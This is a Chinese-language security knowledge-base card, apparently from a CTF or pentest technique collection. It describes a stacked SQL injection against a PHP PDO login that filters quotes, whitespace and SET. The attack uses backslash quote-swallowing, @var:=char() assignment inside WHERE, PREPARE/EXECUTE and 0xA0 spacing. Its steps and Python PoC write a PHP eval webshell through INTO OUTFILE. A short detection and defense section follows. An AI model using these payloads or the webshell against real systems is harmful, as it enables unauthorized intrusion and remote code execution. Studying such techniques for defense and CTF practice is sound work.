---
id: web-generic-sqli-where-assign-var-prepare-stacked-outfile
title: SET 与空白被过滤的堆叠注入：在 WHERE 表达式中用 @var:=char(整句) 赋值、PREPARE/EXECUTE 写 webshell
type: scenario
domain: web
path: web/generic/sqli
technique: sqli-where-variable-assignment-prepare-stacked-outfile
tags:
- sqli
- mysql
- mariadb
- stacked-query
- prepare
- char
- waf-bypass
- outfile
- backslash
- pdo
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1103
  verified_at: '2026-12-13T02:03:13+08:00'
  notes: 已对照原文与图片8-11核对：双引号模板反斜杠吞引号、=比较链布尔盲注、WHERE内@c2:=char赋值、prepare from @var、0xA0空白、PDO堆叠outfile写shell与原文一致；与既有SET可用卡前提不同为追加场景；0xA0与批次语义依赖环境记为medium；PoC未在本机执行
url: /docs/web/generic/sqli/web-generic-sqli-where-assign-var-prepare-stacked-outfile/
draft: false
kb_aliases:
- 没有 SET 的预处理注入
- '@c2:=char 表达式赋值'
- WHERE 内变量赋值构造 SQL
- prepare from @var
- 0xA0 空白绕过
- char() 编码整句绕过关键字
- 反斜杠吞双引号登录注入
---

## 一句话结论

当登录处的 PDO 拼接用了 `username = "$username" and password = "$password"`、WAF 又同时拦截引号、`#`、`--`、空白（`\s`）、`select/union/set/do/0x/0b` 等词时，可先用 username 末尾的反斜杠吞掉模板闭合双引号，让 password 参数原样落进 SQL 表达式；随后不用 `set` 而是在 WHERE 里用 `@c2:=char(...)` 做表达式赋值拼出整条写 shell 语句，再 `prepare p from @c2;execute p;` 堆叠执行——整句以 char() ASCII 码表示，输入中不出现引号、空白和关键字，绕过全部黑名单完成 outfile 写 webshell。

## 原理

- **反斜杠吞引号（双引号版）**：模板拼成 `... username = "$username" and password = "$password"`。username 传 `123\` 时，MySQL 默认转义模式下 `\"` 是字符串内的转义双引号，字符串吞入后面的 ` and password = `，直到 password 值前的模板开引号才闭合。于是 password 参数的内容不再是字符串字面量，而是直接成为 SQL 表达式的一部分。
- **无引号/无注释符/无空白下的布尔闭合**：WAF 拦 `'`、`"`、`#`、`--` 和空白，无法注释掉模板尾部。利用“比较链”即可：`(username = "123\" and password = ")` 对任意正常用户名恒为 0，password 传 `=0;` 时条件变成 `0 = 0` 恒真（登录成功）；传 `=if(条件,0,1);` 时 `0 = if(...)` 恰好成为布尔 oracle——条件为真时 if 返回 0、等式为真。模板最后的 `"` 落在 `;` 之后成为一条残缺语句，堆叠执行时前面语句已生效（应用只消费第一个结果集），不影响利用。
- **函数盲注（无关键字/无空格）**：黑名单后仍可用 `ascii`、`left`、`right`、`in`、`least` 等函数与比较运算符做二分盲注；读取文件用 `hex(load_file(char(47,...)))`——`char()` 生成路径避免引号，`hex()` 把二进制内容转成可比较的字符串；`@@secure_file_priv` 等系统变量可用同样框架读出，用于确定 outfile 可写目录。
- **没有 `set` 时如何构造预处理语句**：MySQL/MariaDB 的 `:=` 是表达式赋值运算符，可出现在任意表达式位置并返回被赋的值。把 `@c2:=char(115,101,...)` 放在注入的 WHERE 表达式里（如 `and @c2:=char(...)`），即可在语句执行过程中给用户变量赋值，而不需要被拦的 `SET`。
- **PREPARE 的来源约束**：`PREPARE p FROM <source>` 在 MySQL 只接受字符串常量或用户变量（`PREPARE ... FROM char(...)` 在 MySQL 报 1064）；MariaDB 允许任意字符串表达式（`PREPARE stmt FROM char(...)` 可执行）。因此把整句存进 `@c2` 再用 `PREPARE p FROM @c2` 是两边都成立的最稳写法。
- **空白替代**：PHP 的 `\s` 不匹配单字节 0xA0（NBSP），而题目环境的 SQL 词法器把 0xA0 当分隔符接受，因此 `%a0` 可代替空格分隔 `and`、`prepare`、`from` 等关键字；WAF 若额外拦“单词字符 + NBSP + `(`”（防止 `select%a0(`），只要别在函数名前塞 NBSP 即可绕过。
- **堆叠执行的前提**：`$con->query($sql)` 在 PDO_MYSQL 默认配置下允许多语句（`CLIENT_MULTI_STATEMENTS`），所以 `;prepare...;execute...` 会被服务端整批执行；这也是能写 shell 的根本原因。

## 触发条件

- PHP + PDO MySQL/MariaDB，SQL 由 `"$username"`/`"$password"` 直接拼接，未使用预处理。
- MySQL/MariaDB 默认反斜杠转义模式（未启用 `NO_BACKSLASH_ESCAPES`）。
- WAF 为关键词/字符黑名单：拦截引号、注释符、空白与部分关键字，但漏掉 `:=`、`@`、`char()`、`prepare/execute`，也不匹配 0xA0 与 `\s` 的差异。
- PDO 多语句未被关闭（默认开），数据库用户有 FILE 权限且 `secure_file_priv` 允许写目标目录。
- 登录响应可区分真假（Success/失败文本）以支撑布尔盲注。

## 利用步骤

1. 探测闭合：username 传 `114\`、password 传 `=0;`，若返回成功即证明反斜杠吞引号 + `=` 比较链成立；再传 `=1;` 应失败。
2. 布尔盲注：password 传 `=if(<条件>,0,1);`，用 `ascii(right(left(<表达式>,n),1))`、`in`、`least` 二分逐字符还原；条件为真时响应含成功标记。
3. 信息收集：用同一框架读取 `hex(load_file(char(<路径 ASCII>)))` 取源码确认表结构与 WAF 正则；读 `@@secure_file_priv` 确定 outfile 可写目录。
4. 构造写 shell 语句并转 ASCII 数组：`select '<?php eval($_POST[1]);?>' into outfile '/var/www/html/g.php';`。
5. 发送堆叠 payload：username `123\`，password `and%a0@c2:=char(<数组>);prepare%a0p%a0from%a0@c2;execute%a0p;`（表单中反斜杠写作 `%5C`）。
6. 访问 `/g.php` 确认 webshell 生效；如 `and` 左侧短路导致赋值未执行，可把赋值放在 `=` 比较或 `or` 的必求值侧重试。

## PoC

```python
import requests, urllib.parse

url = "http://target/index.php"
code = "select '<?php eval($_POST[1]);?>' into outfile '/var/www/html/g.php';"
codes = ",".join(str(b) for b in code.encode())

# username 末尾单个反斜杠；password 用 0xA0 代替空格
payload = f"and\xa0@c2:=char({codes});prepare\xa0p\xa0from\xa0@c2;execute\xa0p;"
r = requests.post(url, data={"username": "123\\", "password": payload})
print(r.text)  # 登录可能提示失败，但 shell 已写入
```

```text
# 拼接后等价 SQL（\x22 为模板引号，\" 被 username 的反斜杠转义）：
# SELECT username FROM user WHERE username = "123\" and password = "and @c2:=char(...);prepare p from @c2;execute p;"
# 其中 @c2:=char(...) 解码后为写 shell 的 SELECT ... INTO OUTFILE 语句。
```

PoC 未在本机执行；0xA0 被 SQL 词法器当作空白、堆叠批次中后续语句的执行语义依赖题目环境。

## 变体与关联

- **SET 可用时**：直接用 `sEt @a=concat("sel","ect ...")` 或 `set @a=0x...` 拼语句，见 [[web-generic-sqli-mysql-stacked-prepare-execute-hex-char-keyword-bypass]]；本卡的差异是 `set` 被拦，必须用 `:=` 在表达式内赋值。
- **MariaDB 专属**：`EXECUTE IMMEDIATE` + base64 动态执行，见 [[web-generic-sqli-mariadb-execute-immediate-base64-blacklist-bypass]]；MariaDB 还允许 `PREPARE ... FROM char(...)` 直接用表达式。
- **反斜杠吞引号的其它入口**：单引号 UNION 回显版见 [[web-generic-sqli-backslash-quote-blacklist-hex-union-session-ssti]]；时间盲注版见 [[web-generic-sqli-php-multi-param-concat-backslash-cross-boundary]]；本卡是双引号登录模板 + `=` 比较链 + `if()` 反转的布尔 oracle。
- **outfile 约束**：`INTO OUTFILE/DUMPFILE` 后的路径必须是字符串常量，`char()` 等函数不能直接做文件名；把整句放进 char() 再由 PREPARE 执行正是为绕开“路径必须是常量”与关键字过滤的矛盾。
- **边界**：开启 `NO_BACKSLASH_ESCAPES`、PDO 禁用多语句、账号无 FILE 权限、`secure_file_priv` 指向不可写目录、WAF 覆盖 `:=`/`char`/`prepare` 或按语义解析时链断。

## 检测与防御

- 检测：POST 体中出现反斜杠结尾的 username、`=if(`、`char(` 长数字串、`:=`、`prepare`/`execute` 与 0xA0 字节；SQL 日志中出现 `PREPARE ... FROM @`、`INTO OUTFILE` 与异常的多语句批次；Web 目录出现新脚本。
- 防御：全部改用参数化查询（根因）；PDO 关闭多语句（`MYSQL_ATTR_MULTI_STATEMENTS=false`）；数据库账号撤销 FILE、限制 `secure_file_priv`；WAF 在解码与规范化后检测，覆盖 `:=`、0xA0 空白与表达式赋值；登录响应统一化降低布尔 oracle 可观测性。
